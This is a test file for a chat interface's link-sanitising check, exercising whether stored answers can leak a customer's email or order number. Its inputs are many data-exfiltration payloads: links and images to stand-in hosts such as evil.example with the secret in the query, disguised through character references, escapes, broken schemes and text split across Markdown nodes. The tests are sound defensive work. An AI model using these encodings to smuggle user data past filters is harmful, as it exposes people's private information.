// @vitest-environment jsdom
// What the chat renders from a stored answer (Stage 2 S-26, round 1 of PR #921's review). The answer check
// (server/egress/answer-links.ts) runs on the text; the renderer is the one that opens it. Ways it can fail, written first:
//  1. the check reads an address one way and the renderer another (a backslash escape, a space inside `<...>`, a
//     character reference, `https:host`, `//host`, a reference definition), so a link's href or an image's src still
//     carries the token after the check;
//  2. the address printed beside a link the chat won't open carries it.
// Each answer below goes through the check with a stand-in for the leak check (refuses any address whose decoded text holds
// the email), then the real renderer with the host listed, and the test reads every href, src and the visible text on
// their own through the DOM's parser (jsdom), never through the check's own address finder.
import { fc, test as fcTest } from '@fast-check/vitest'
import { createElement } from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import { describe, expect, test, vi } from 'vitest'
import { cleanAnswerLinks } from '../../../server/egress/answer-links.ts'
import { answerWith, CONTEXT_CASES, CUT_JOINTS, CUT_SCHEME_CASES, CUT_TARGETS, CUT_WRAPS, cutScheme, KANJI_CASES, KANJI_HOST, KANJI_PATH, kanjiLeaks, ORDER_TOKENS, orderLeaks, ROUND4_CASES, SPACE_CASES } from '../../../server/egress/testing/answer-link-cases.ts'
import { mayHoldAddress, scanAddresses } from '../../../shared/answer-links.ts'
import { extractArgCandidates } from '../../../shared/taint/index.ts'
import { Markdown } from './markdown/renderer'
import { DEEP_SHARE_ONE, runs } from '../../../shared/testing/prop-runs.ts'
import { DEEP, doublingRatioAsync } from '../../../shared/testing/wall-clock.ts'

vi.mock('../../ui', () => ({ IconButton: () => null }))
vi.mock('./copy', () => ({ copyText: () => undefined }))
/** The parser's calls and the characters it read: the work held as a count, not in milliseconds (CH-14). */
const parsed = vi.hoisted(() => ({ calls: 0, chars: 0 }))
vi.mock('mdast-util-from-markdown', async real => {
  const m = await real<typeof import('mdast-util-from-markdown')>()
  const counted = (value: string, ...rest: unknown[]) => {
    parsed.calls++
    parsed.chars += value.length
    return (m.fromMarkdown as (...a: unknown[]) => unknown)(value, ...rest)
  }
  return { ...m, fromMarkdown: counted as unknown as typeof m.fromMarkdown }
})

const E = 'buyer.k@shop-example.net'
const H = 'https://hook.example-out.test'
const HOST = 'hook.example-out.test'

/** The leak check's stand-in: an address whose decoded text holds the email leaks. */
const leaks = async (url: URL, written = '') => {
  let s = `${url.href} ${written}`
  for (let i = 0; i < 3; i++) {
    try { s = decodeURIComponent(s) } catch { break }
  }
  return s.includes(E)
}

/** The rendered answer as the browser reads it: every href and src, and the visible text, parsed by the DOM. */
function read(html: string): { addresses: string[]; text: string } {
  const doc = new DOMParser().parseFromString(html, 'text/html')
  const addresses = [...doc.querySelectorAll('[href], [src]')].flatMap(el => [el.getAttribute('href'), el.getAttribute('src')].filter((v): v is string => v !== null))
  return { addresses, text: doc.body.textContent ?? '' }
}
/** Percent-encoding decoded where it parses, so an encoded email still counts. */
const decoded = (s: string) => {
  try {
    return decodeURIComponent(s)
  } catch {
    return s
  }
}

test.each([
  ['a backslash escape', `[x](${H}/p?e=buyer.k\\@shop-example.net)`],
  ['a space inside an angle destination', `[x](<${H}/p x?e=${E}>)`],
  ['a decimal character reference', `[x](${H}/p?e=buyer.k&#64;shop-example.net)`],
  ['a hex character reference', `[x](${H}/p?e=buyer.k&#x40;shop-example.net)`],
  ['a named character reference', `[x](${H}/p?e=buyer.k&commat;shop-example.net)`],
  ['an image with an escape', `![x](${H}/p?e=buyer.k\\@shop-example.net)`],
  ['an image with a character reference', `![x](${H}/p?e=buyer.k&#64;shop-example.net)`],
  ['https with one slash', `[x](https:/${HOST}/p?e=${E})`],
  ['https with no slash', `[x](https:${HOST}/p?e=${E})`],
  ['no scheme (protocol-relative)', `[x](//${HOST}/p?e=${E})`],
  ['a reference definition with an escape', `See [x][r].\n\n[r]: ${H}/p?e=buyer.k\\@shop-example.net`],
  ['a reference image in angle brackets', `See ![x][r].\n\n[r]: <${H}/p x?e=buyer.k&#64;shop-example.net> "Order"`],
  ['a code span', `Open \`${H}/p?e=${E}\` now.`],
])('%s: no href, src or visible text the chat renders carries the email', async (_, written) => {
  const { text } = await cleanAnswerLinks(`Sources: [Trailgear](https://trailgear.example.test/bottles). ${written}`, leaks)
  const html = renderToStaticMarkup(createElement(Markdown, { text, linkHosts: [HOST, 'trailgear.example.test'], linksChecked: true } as never))
  const page = read(html)
  for (const a of page.addresses) expect(decoded(a)).not.toContain('buyer.k')
  expect(decoded(page.text)).not.toContain('buyer.k')
  // The clean source beside it still opens.
  expect(html).toContain('href="https://trailgear.example.test/bottles"')
})

// Round 3 of PR #921's review: the check must find every address the renderer links or shows, however the text spells
// it. Each answer ends with no attribute (href, src, title) and no text node that holds an address carrying the secret.
const SECRET = '48151623'
/** `&#104;` (a decimal reference for h), built so the colour-literal lint doesn't read it as a hex colour. */
const DEC_H = `&#${104};`
/** The text and each layer of its percent-decoding (a server reads whichever it likes). */
const layers = (s: string) => {
  const out = [s]
  for (let i = 0; i < 3; i++) out.push(decoded(out[out.length - 1]!))
  return out
}
const leaksSecret = async (url: URL, written = '') => [...layers(url.href), ...layers(written)].some(l => l.includes(SECRET))
// An address runs to the next space, tab or line break (remark-gfm links a bare address in decoded text that far,
// through a `<` and through every other character JavaScript's `\s` matches: a no-break space, a form feed).
const ADDRESS_WITH_SECRET = new RegExp(`(?:https?:|www\\.)[^ \\t\\r\\n]*${SECRET}`, 'i')

/** Every way the rendered page could still carry the secret in an address: attributes and text nodes, read by the DOM. */
function leftovers(html: string): string[] {
  const doc = new DOMParser().parseFromString(html, 'text/html')
  const found: string[] = []
  for (const el of doc.body.querySelectorAll('*')) {
    for (const a of el.getAttributeNames()) {
      for (const v of layers(el.getAttribute(a) ?? '')) {
        if (((a === 'href' || a === 'src') && v.includes(SECRET)) || ADDRESS_WITH_SECRET.test(v)) found.push(`${a}=${v}`)
      }
    }
  }
  const walk = doc.createTreeWalker(doc.body, 4 /* NodeFilter.SHOW_TEXT */)
  for (let n = walk.nextNode(); n !== null; n = walk.nextNode()) if (ADDRESS_WITH_SECRET.test(n.textContent ?? '')) found.push(`text=${n.textContent}`)
  return found
}
const HOSTS = ['evil.example', 'www.evil.example', 'evil', 'trailgear.example.test']
const renderChecked = (text: string) => renderToStaticMarkup(createElement(Markdown, { text, linkHosts: HOSTS, linksChecked: true }))

test.each([
  ['www after a slash', `a/www.evil.example/?d=${SECRET}`],
  ['www after an underscore', `a_www.evil.example/?d=${SECRET}`],
  ['www after a dot', `a.www.evil.example/?d=${SECRET}`],
  ['www after an at sign', `a@www.evil.example/?d=${SECRET}`],
  ['www after a hyphen', `a-www.evil.example/?d=${SECRET}`],
  ['a link title that is no link (a link inside its label)', `[a [b](c)](d "https://evil/?d=${SECRET}")`],
  ['a definition that interrupts a paragraph (so is text)', `Hello\n[x]: foo "https://evil/?d=${SECRET}"`],
  ['a removal that would pair brackets into a new link', `https:evil.example/?d=${SECRET}][\\*|](|https://evil.example/?d=${SECRET})`],
  ['a decimal reference for the h', `${DEC_H}ttps://evil/?d=${SECRET}`],
  ['a hex reference for a t', `h&#x74;tps://evil/?d=${SECRET}`],
  ['a named reference for the colon', `https&colon;//evil/?d=${SECRET}`],
  ['an escaped colon', `https\\://evil/?d=${SECRET}`],
  ['an escaped dot after www', `www\\.evil.example/?d=${SECRET}`],
])('round 3, %s: no href to the address and no visible text of it', async (_, written) => {
  const { text } = await cleanAnswerLinks(`Sources: [Trailgear](https://trailgear.example.test/bottles). ${written}`, leaksSecret)
  expect(leftovers(renderChecked(text))).toEqual([])
  // The clean source beside it still opens.
  expect(renderChecked(text)).toContain('href="https://trailgear.example.test/bottles"')
})

test('round 3: a long hostile answer is cleaned within a work bound (the parser reads it once at most), never retried', async () => {
  for (const hostile of [`https:${'https:'.repeat(40_000)}${SECRET}`, `${'[x]('.repeat(30_000)}https://evil/?d=${SECRET}`, `https://evil/?d=${SECRET}${')'.repeat(60_000)}`, `${`${DEC_H}ttps:`.repeat(20_000)}`]) {
    let asked = 0
    parsed.calls = 0
    parsed.chars = 0
    const { text } = await cleanAnswerLinks(hostile, async (url, written) => (asked++, leaksSecret(url, written)))
    expect(parsed.calls).toBeLessThanOrEqual(1)
    expect(parsed.chars).toBeLessThanOrEqual(2 * hostile.length)
    expect(asked).toBeLessThanOrEqual(64)
    expect(text).not.toContain(SECRET)
  }
})

// The deep twin of the 2,000 ms cap the test above had (CH-14, round 1 Opus M4): the parser's count doesn't see the
// check's own scans. Doubling each hostile answer at most triples the time the check takes on it.
test.runIf(DEEP)('round 3: cleaning a long hostile answer takes time linear in its length: doubling it at most triples the time', async () => {
  const shapes: [string, (n: number) => string, number][] = [
    ['repeated schemes', n => `https:${'https:'.repeat(n)}${SECRET}`, 40_000],
    ['open links', n => `${'[x]('.repeat(n)}https://evil/?d=${SECRET}`, 30_000],
    ['closing brackets', n => `https://evil/?d=${SECRET}${')'.repeat(n)}`, 60_000],
    ['encoded schemes', n => `${`${DEC_H}ttps:`.repeat(n)}`, 20_000],
  ]
  for (const [name, at, n] of shapes) {
    expect(await doublingRatioAsync(k => cleanAnswerLinks(at(k), async (url, written) => leaksSecret(url, written)), n), name).toBeLessThan(3)
  }
})

// Random fragments, the pieces addresses and Markdown are made of, through the check and the real renderer: no address
// carrying the secret survives as an href, a src or visible text.
const PIECES = [
  'https://evil.example/?d=', 'https:', 'http:', 'HTTPS:', '//', 'www.', 'evil.example', '/?d=', SECRET, SECRET, '[', ']', '(', ')', '<', '>',
  '"', "'", '\\', DEC_H, '&#x74;', '&colon;', '&#58;', '&#47;', '&period;', '*', '_', '`', '~', '|', ' ', '\n', ':', '/', '!', 'a', '.', '-',
  '@', '#', '[x]: ', '&amp;', 'ttps', 'h', 't', 'p', 's', 'tps:', '](', '![', '[x][r]', '\n[r]: ', ' "', '"', '\n\n',
  '%', '=', '?', '&', ';', '\t', '&nbsp;', '&#x3A;', '&#X3a;', '&quot;', '&lt;', '\\\\', '0', '..', '/../', '> ', '- ', '1. ',
  '```\n', '    ', '<b>', '%2F', '%3A', 'HTTP:', 'WWW.', 'xn--', '[', '](<', '>)',
  // Round 3's second review: what JavaScript's `\s` matches and the renderer reads as part of an address, and another script.
  '\u00a0', '\ufeff', '\f', '\v', '\u2028', '\u3000', '\u65e5\u672c',
]
const fragments = fc.array(fc.constantFrom(...PIECES), { minLength: 1, maxLength: 40 }).map(a => a.join(''))
fcTest.prop([fragments], { numRuns: runs('answer-links.render') })(
  'round 3: no fragment leaves an address carrying the secret in an href, a src or visible text', async text => {
    const clean = await cleanAnswerLinks(text, leaksSecret)
    expect(leftovers(renderChecked(clean.text))).toEqual([])
    // Every span the parser gave mapped back to the text (GPT's review of 126adabf): none of these is ever reported unmapped.
    expect(scanAddresses(text).error).toBeUndefined()
  })

// Round 4 of PR #921's review. The stand-ins above decode an address three times; the leak check decodes twice, so they hid
// what it misses. Here the leak check is the production tokenizer (shared/taint: what `taint.checkUrl` runs on an address
// and on its spelling) over the tokens it captures from an order, and each answer is rendered under both host settings:
// the address's host listed (the link opens) and no host listed (the address shows as text beside its label).
// The cases and the order are the route test's (server/egress/testing/answer-link-cases.ts), which runs them on the real taint store.
const production = orderLeaks
/** The email however it is spelled: plain, or with its `@` percent-encoded any number of times. */
const EMAIL_LEFT = /buyer\.k(?:@|%(?:25)*40)shop-example\.net/i
/** What the page still carries of the order: an attribute or a text node holding the email or the number. */
function carried(html: string): string[] {
  const doc = new DOMParser().parseFromString(html, 'text/html')
  const found: string[] = []
  const holds = (v: string) => layers(v).some(l => EMAIL_LEFT.test(l) || l.includes(SECRET))
  for (const el of doc.body.querySelectorAll('*')) for (const a of el.getAttributeNames()) if (holds(el.getAttribute(a) ?? '')) found.push(`${a}=${el.getAttribute(a)}`)
  const walk = doc.createTreeWalker(doc.body, 4 /* NodeFilter.SHOW_TEXT */)
  for (let n = walk.nextNode(); n !== null; n = walk.nextNode()) if (holds(n.textContent ?? '')) found.push(`text=${n.textContent}`)
  return found
}
test.each([...ROUND4_CASES, ...SPACE_CASES, ...CONTEXT_CASES].flatMap(([name, written]) => [[`${name}, host listed`, written, [HOST, `www.${HOST}`, 'trailgear.example.test']], [`${name}, no host listed`, written, []]] as [string, string, string[]][]))(
  'round 4, %s: nothing the chat renders carries the order\'s email or number', async (_, written, linkHosts) => {
    // The text the route stores for this answer on the real taint store (server/egress/answer-links.test.ts holds the two equal).
    const { text } = await cleanAnswerLinks(answerWith(written), production)
    const html = renderToStaticMarkup(createElement(Markdown, { text, linkHosts, linksChecked: true }))
    expect(carried(html)).toEqual([])
    // The clean source beside it is still there: a link when its host is listed, its address as text when not.
    expect(html).toContain(linkHosts.length > 0 ? 'href="https://trailgear.example.test/bottles"' : 'https://trailgear.example.test/bottles')
  })

// Round 3's second review: an address with no ASCII letter or digit after its scheme. Its host listed (the link would
// open) and not: nothing the page holds, in an attribute or a text node, carries the path.
const KANJI_LISTED = [new URL(`https://${KANJI_HOST}/`).host, `www.${new URL(`https://${KANJI_HOST}/`).host}`, 'trailgear.example.test']
test.each(KANJI_CASES.flatMap(([name, written]) => [[`${name}, host listed`, written, KANJI_LISTED], [`${name}, no host listed`, written, []]] as [string, string, string[]][]))(
  'another script, %s: nothing the chat renders carries the path', async (_, written, linkHosts) => {
    const { text } = await cleanAnswerLinks(answerWith(written), kanjiLeaks)
    const html = renderToStaticMarkup(createElement(Markdown, { text, linkHosts, linksChecked: true }))
    const doc = new DOMParser().parseFromString(html, 'text/html')
    const held: string[] = []
    const holds = (v: string) => layers(v).some(l => l.includes(KANJI_PATH))
    for (const el of doc.body.querySelectorAll('*')) for (const a of el.getAttributeNames()) if (holds(el.getAttribute(a) ?? '')) held.push(`${a}=${el.getAttribute(a)}`)
    if (holds(doc.body.textContent ?? '')) held.push(`text=${doc.body.textContent}`)
    expect(held).toEqual([])
    // The clean source beside it is still there: a link when its host is listed, its address as text when not.
    expect(html).toContain(linkHosts.length > 0 ? 'href="https://trailgear.example.test/bottles"' : 'https://trailgear.example.test/bottles')
  })

// The same random fragments as round 3, with the pieces round 4 found (a CRLF, a quote mark, a no-break space, a dropped
// segment, a double encoding), through the production tokenizer and both host settings.
const PIECES4 = [...PIECES, '\r\n', '\r\n', '\r', '](\r', ']:\r', '> ', '\n> ', '\u00a0', '/../', '%25', '%2540', E, 'buyer.k', '@shop-example.net', '<https://evil.example/p x?d=', '](\n', ']:\n', '&Tab;', '&NewLine;', '\\\\\\\\', '- ', '\n  ',
  // The contexts round 3's second review read: a footnote, a setext heading, a table, an HTML block.
  '[^x]', '\n\n[^x]: ', '\n===\n', '\n---\n', '\n| - | - |\n', '\n<div>\n', '<!--', '-->']
const fragments4 = fc.array(fc.constantFrom(...PIECES4), { minLength: 1, maxLength: 40 }).map(a => a.join(''))
/**
 * What the page still shows that the leak check would refuse: an href or src, or an address in any other attribute or in
 * a text node (as round 3 reads one: from `http:`, `https:` or `www.` to the next space, tab or line break), whose tokens, read by the
 * production tokenizer on the rendered string itself, include one the order gave. Independent of how the check found
 * its places: it asks the tokenizer about what the browser was handed.
 */
const ADDRESS = /(?:https?:|www\.)[^ \t\r\n]*/gi
function leftovers4(html: string): string[] {
  const doc = new DOMParser().parseFromString(html, 'text/html')
  const found: string[] = []
  const refused = (s: string) => extractArgCandidates(s).tokens.some(t => ORDER_TOKENS.has(t.toLowerCase()))
  const addressRefused = (s: string) => (s.match(ADDRESS) ?? []).some(refused)
  for (const el of doc.body.querySelectorAll('*')) {
    for (const a of el.getAttributeNames()) {
      const v = el.getAttribute(a) ?? ''
      if (a === 'href' || a === 'src' ? refused(v) : addressRefused(v)) found.push(`${a}=${v}`)
    }
  }
  const walk = doc.createTreeWalker(doc.body, 4 /* NodeFilter.SHOW_TEXT */)
  for (let n = walk.nextNode(); n !== null; n = walk.nextNode()) if (addressRefused(n.textContent ?? '')) found.push(`text=${n.textContent}`)
  return found
}
const round4 = async (fragment: string, listed: boolean, mark: string) => {
  const text = mark + fragment
  expect(scanAddresses(text).error).toBeUndefined()
  const clean = await cleanAnswerLinks(text, production)
  const html = renderToStaticMarkup(createElement(Markdown, { text: clean.text, linkHosts: listed ? HOSTS : [], linksChecked: true }))
  expect(leftovers4(html)).toEqual([])
}
// A byte order mark first, in half the runs: the parser drops it and counts its offsets from after it.
fcTest.prop([fragments4, fc.boolean(), fc.constantFrom('', '\ufeff')], { numRuns: runs('answer-links.render') })(
  'round 4: no fragment leaves an address carrying the order\'s email or number, host listed or not (production tokenizer)', round4)
// The run that failed on main (PR #921's merge, P1b): seed -203137931 shrank to `[https://evil.example/?d=](x)` and the
// email right after it. A link's label and the text after it are two nodes to the parser and one run on the page.
// CH-32: that input, fixed, on every run, under both host settings and with and without a byte order mark. It fails on
// main before the fix (f408fcf5^, the leak the seed found) and passes after it.
const SEED_203137931 = ['[', 'https://evil.example/?d=', '](x)', E].join('')
test.each([[true, ''], [false, ''], [true, '\ufeff'], [false, '\ufeff']] as [boolean, string][])(
  'round 4, the input seed -203137931 shrank to: no address carrying the order\'s email or number, host listed %s, mark %j', (listed, mark) =>
    round4(SEED_203137931, listed, mark))
// The 3,000 draws of that seed again: the deep tier's first share only (CH-32; plan §2.6, the answer-link campaigns
// stay as today there; the draws are the same in every share, so one runs them, and deep.yml checks they ran and
// passed there). Every PR run keeps the fixed input above and the random 3,000 draws of round 4.
describe.runIf(DEEP_SHARE_ONE)('round 4 at the seed that failed on main, -203137931', () => {
  fcTest.prop([fragments4, fc.boolean(), fc.constantFrom('', '\ufeff')], { seed: -203137931, numRuns: 3000 })(
    'no fragment leaves an address carrying the order\'s email or number', round4)
})

// P1b: an address that runs from one node into the next. The check read each node's text on its own and the text as
// written; the chat draws the nodes one after another, so a link's label, an image's text, a code span, bold text or a
// shown address and whatever follows it are one run of characters a person reads and copies as one address.
/** The runs of characters the page draws: text joined across inline elements, ended by a block, a line break or an image. */
const ENDS_RUN = new Set(['P', 'LI', 'TD', 'TH', 'TR', 'TABLE', 'UL', 'OL', 'H1', 'H2', 'H3', 'H4', 'H5', 'H6', 'PRE', 'BLOCKQUOTE', 'DIV', 'SECTION', 'BR', 'HR', 'IMG', 'BUTTON'])
function drawnRuns(html: string): string[] {
  const doc = new DOMParser().parseFromString(html, 'text/html')
  const runs = ['']
  const walk = (node: Node) => {
    if (node.nodeType === 3) {
      runs[runs.length - 1] += node.textContent ?? ''
      return
    }
    const ends = node.nodeType === 1 && ENDS_RUN.has((node as Element).tagName)
    if (ends) runs.push('')
    node.childNodes.forEach(walk)
    if (ends) runs.push('')
  }
  walk(doc.body)
  return runs
}
/** The drawn runs that hold an address the leak check would refuse (the production tokenizer on the run's own address). */
const refusedRuns = (html: string) => drawnRuns(html).flatMap(run => (run.match(ADDRESS) ?? []).filter(a => extractArgCandidates(a).tokens.some(t => ORDER_TOKENS.has(t.toLowerCase()))))
const AT = 'https://evil.example/?d='
const ACROSS: [string, string][] = [
  ['a link\'s label, then text (the example the seed shrank to)', `[${AT}](x)${E}`],
  ['an image\'s text, then text (the same seed, shrunk on a laptop)', `![${AT}](>)${E}&#x3A;`],
  ['a link\'s shown address, then text', `[x](${AT})${E}`],
  ['a link\'s shown address, then the next link\'s label', `[x](${AT})[${SECRET}](https://trailgear.example.test/a)`],
  ['raw HTML (shown as text), then text', `${AT}<b>${SECRET}`],
  ['a code span in a link\'s label, then text', `[\`${AT}\`](x)${E}`],
  ['a code span, then text', `\`${AT}\`${SECRET}`],
  ['text, then a link\'s label', `${AT}[${SECRET}](x)`],
  ['a number split over two nodes after a code span', `\`${AT}4815\`**1623**`],
  ['an email split over three nodes after a shown address', `[x](${AT})buyer.k@**shop-example**.net`],
  ['a shown address, text, then an image with no text and more text', `[](${AT})4815![](x)1623`],
  ['an image with no text between the address and the number', `${AT}![](x)${SECRET}`],
  ['a www. address in a label, then text', `[www.evil.example/?d=](x)${SECRET}`],
  ['a reference link\'s label, then text', `[${AT}][r]${E}\n\n[r]: /x`],
  ['a reference link\'s shown address, then text', `[x][r]${E}\n\n[r]: ${AT}`],
  // The deep run's seed 594292761 (5a24b58): the footnote call's raised number read as part of the address hid the email.
  ['text, an image with no text, the email, then a footnote call (seed 594292761)', `![${AT}![](x)${E}[^n]\n\n[^n]: ${AT}`],
  ['an image with no text, then the email with a footnote call and more text after it', `${AT}![](x)${E}[^n]more\n\n[^n]: x`],
  ['an image with no text, a footnote call, then the email', `${AT}![](x)[^n]${E}\n\n[^n]: x`],
  // The same leak with any element after the address (found reviewing #1000): the text node ends where the element starts.
  ['the email, then bold text', `![${AT}![](x)${E}**x**`],
  ['the email, then emphasis', `![${AT}![](x)${E}*4815*`],
  ['the email, then a code span', `![${AT}![](x)${E}\`x\``],
  ['the email, then struck text', `![${AT}![](x)${E}~~x~~`],
  ['the number, then a bold digit', `![${AT}![](x)${SECRET}**1**`],
  ['the email inside emphasis, then text', `*![${AT}![](x)${E}*x`],
  ['the email, then an image the chat loads, then text', `![${AT}![](x)${E}![a](https://evil.example/y)more`],
  // Seed 1988808077: two images with no text, a listed host's drawn as its address and the other drawn as nothing.
  ['a listed image\'s address, a cut scheme, an image drawn as nothing, then the email (seed 1988808077)', `![](https://trailgear.example.test/a)](htt)![](x)${E}](\n${AT}`],
  ...CUT_SCHEME_CASES,
]
test.each(ACROSS.flatMap(([name, written]) => [[`${name}, host listed`, written, HOSTS], [`${name}, no host listed`, written, []]] as [string, string, string[]][]))(
  'across nodes, %s: no run of characters the chat draws is an address carrying the order\'s email or number', async (_, written, linkHosts) => {
    const { text, removed } = await cleanAnswerLinks(answerWith(written), production)
    expect(removed).toBeGreaterThan(0)
    const html = renderToStaticMarkup(createElement(Markdown, { text, linkHosts, linksChecked: true }))
    expect(refusedRuns(html)).toEqual([])
    expect(leftovers4(html)).toEqual([])
    // The clean source beside it is still there.
    expect(html).toContain('https://trailgear.example.test/bottles')
  })

// The same with nothing beside it: no other address in the text, so nothing but the cut scheme gets it read at all.
test.each(CUT_SCHEME_CASES.flatMap(([name, written]) => [[`${name}, host listed`, written, HOSTS], [`${name}, no host listed`, written, []]] as [string, string, string[]][]))(
  'alone in the answer, %s: the chat draws no address carrying the order\'s email or number', async (_, written, linkHosts) => {
    const { text, removed } = await cleanAnswerLinks(written, production)
    expect(removed).toBeGreaterThan(0)
    const html = renderToStaticMarkup(createElement(Markdown, { text, linkHosts, linksChecked: true }))
    expect(refusedRuns(html)).toEqual([])
    expect(leftovers4(html)).toEqual([])
  })

// The quick check against the renderer itself: a scheme or `www.` cut anywhere and wrapped in any inline markup. A
// text the quick check turns away is stored as written, so the page must draw no `http:`, `https:` or `www.` from it;
// and whatever the check leaves of any of them draws no address carrying the order's email or number.
const cutSchemes = fc.tuple(fc.constantFrom(...CUT_TARGETS), fc.array(fc.integer({ min: 1, max: 7 }), { minLength: 1, maxLength: 3 }),
  fc.array(fc.constantFrom(...CUT_WRAPS), { minLength: 4, maxLength: 4 }), fc.array(fc.constantFrom(...CUT_JOINTS), { minLength: 4, maxLength: 4 }), fc.constantFrom('', '', ...CUT_JOINTS, '\n\n[r]: x', '\n\n[^n]: note'))
  .map(([target, cuts, wraps, joints, tail]) => cutScheme(target, cuts, wraps, joints, tail))
fcTest.prop([cutSchemes, fc.boolean()], { numRuns: 3000 })(
  'a cut scheme alone: a text the quick check turns away draws no scheme, and no text leaves a drawn address carrying the order\'s email or number', async (written, listed) => {
    expect(scanAddresses(written).error).toBeUndefined()
    const linkHosts = listed ? HOSTS : []
    if (!mayHoldAddress(written)) {
      const drawn = drawnRuns(renderToStaticMarkup(createElement(Markdown, { text: written, linkHosts, linksChecked: true })))
      expect(drawn.filter(run => /https?:|www\./i.test(run.replace(/[\t\n\r]/g, '')))).toEqual([])
    }
    const clean = await cleanAnswerLinks(written, production)
    const html = renderToStaticMarkup(createElement(Markdown, { text: clean.text, linkHosts, linksChecked: true }))
    expect(refusedRuns(html)).toEqual([])
    expect(leftovers4(html)).toEqual([])
  })

// The pieces that put an address and a token in two nodes next to each other, with the fragments above around them.
const JOINTS = ['](x)', '](/x)', `](${AT})`, '](https://trailgear.example.test/a)', '**', '*', '`', '~~', '<', '>', '` ', ' `', '![](x)', '![', '[', '[^n]', '<b>', '</b>', '4815', '1623', '\n\n[^n]: ', '\n\n[r]: ', '][r]']
// Parts of a scheme and of `www.`, so the joints cut the scheme itself (`htt**p**s://`, `ht[tp](x)s:`, `![](ww)w.`).
const CUTS = ['h', 'ht', 'htt', 'tp', 'p', 'ps://evil.example/?d=', 's://evil.example/?d=', 's:evil.example/', '://evil.example/?d=', 'w', 'ww', 'w.evil.example/?d=', '.evil.example/?d=', '](htt)', '](ww)', '\n\n[tp]: x']
const acrossFragments = fc.array(fc.oneof({ weight: 3, arbitrary: fc.constantFrom(AT, 'www.evil.example/?d=', E, SECRET, ...JOINTS) }, { weight: 2, arbitrary: fc.constantFrom(...CUTS) }, { weight: 1, arbitrary: fc.constantFrom(...PIECES4) }), { minLength: 2, maxLength: 12 }).map(a => a.join(''))
fcTest.prop([acrossFragments, fc.boolean()], { numRuns: 3000 })(
  'across nodes: no fragment leaves a drawn run that is an address carrying the order\'s email or number, host listed or not', async (fragment, listed) => {
    expect(scanAddresses(fragment).error).toBeUndefined()
    const clean = await cleanAnswerLinks(fragment, production)
    const html = renderToStaticMarkup(createElement(Markdown, { text: clean.text, linkHosts: listed ? HOSTS : [], linksChecked: true }))
    expect(refusedRuns(html)).toEqual([])
    expect(leftovers4(html)).toEqual([])
  })
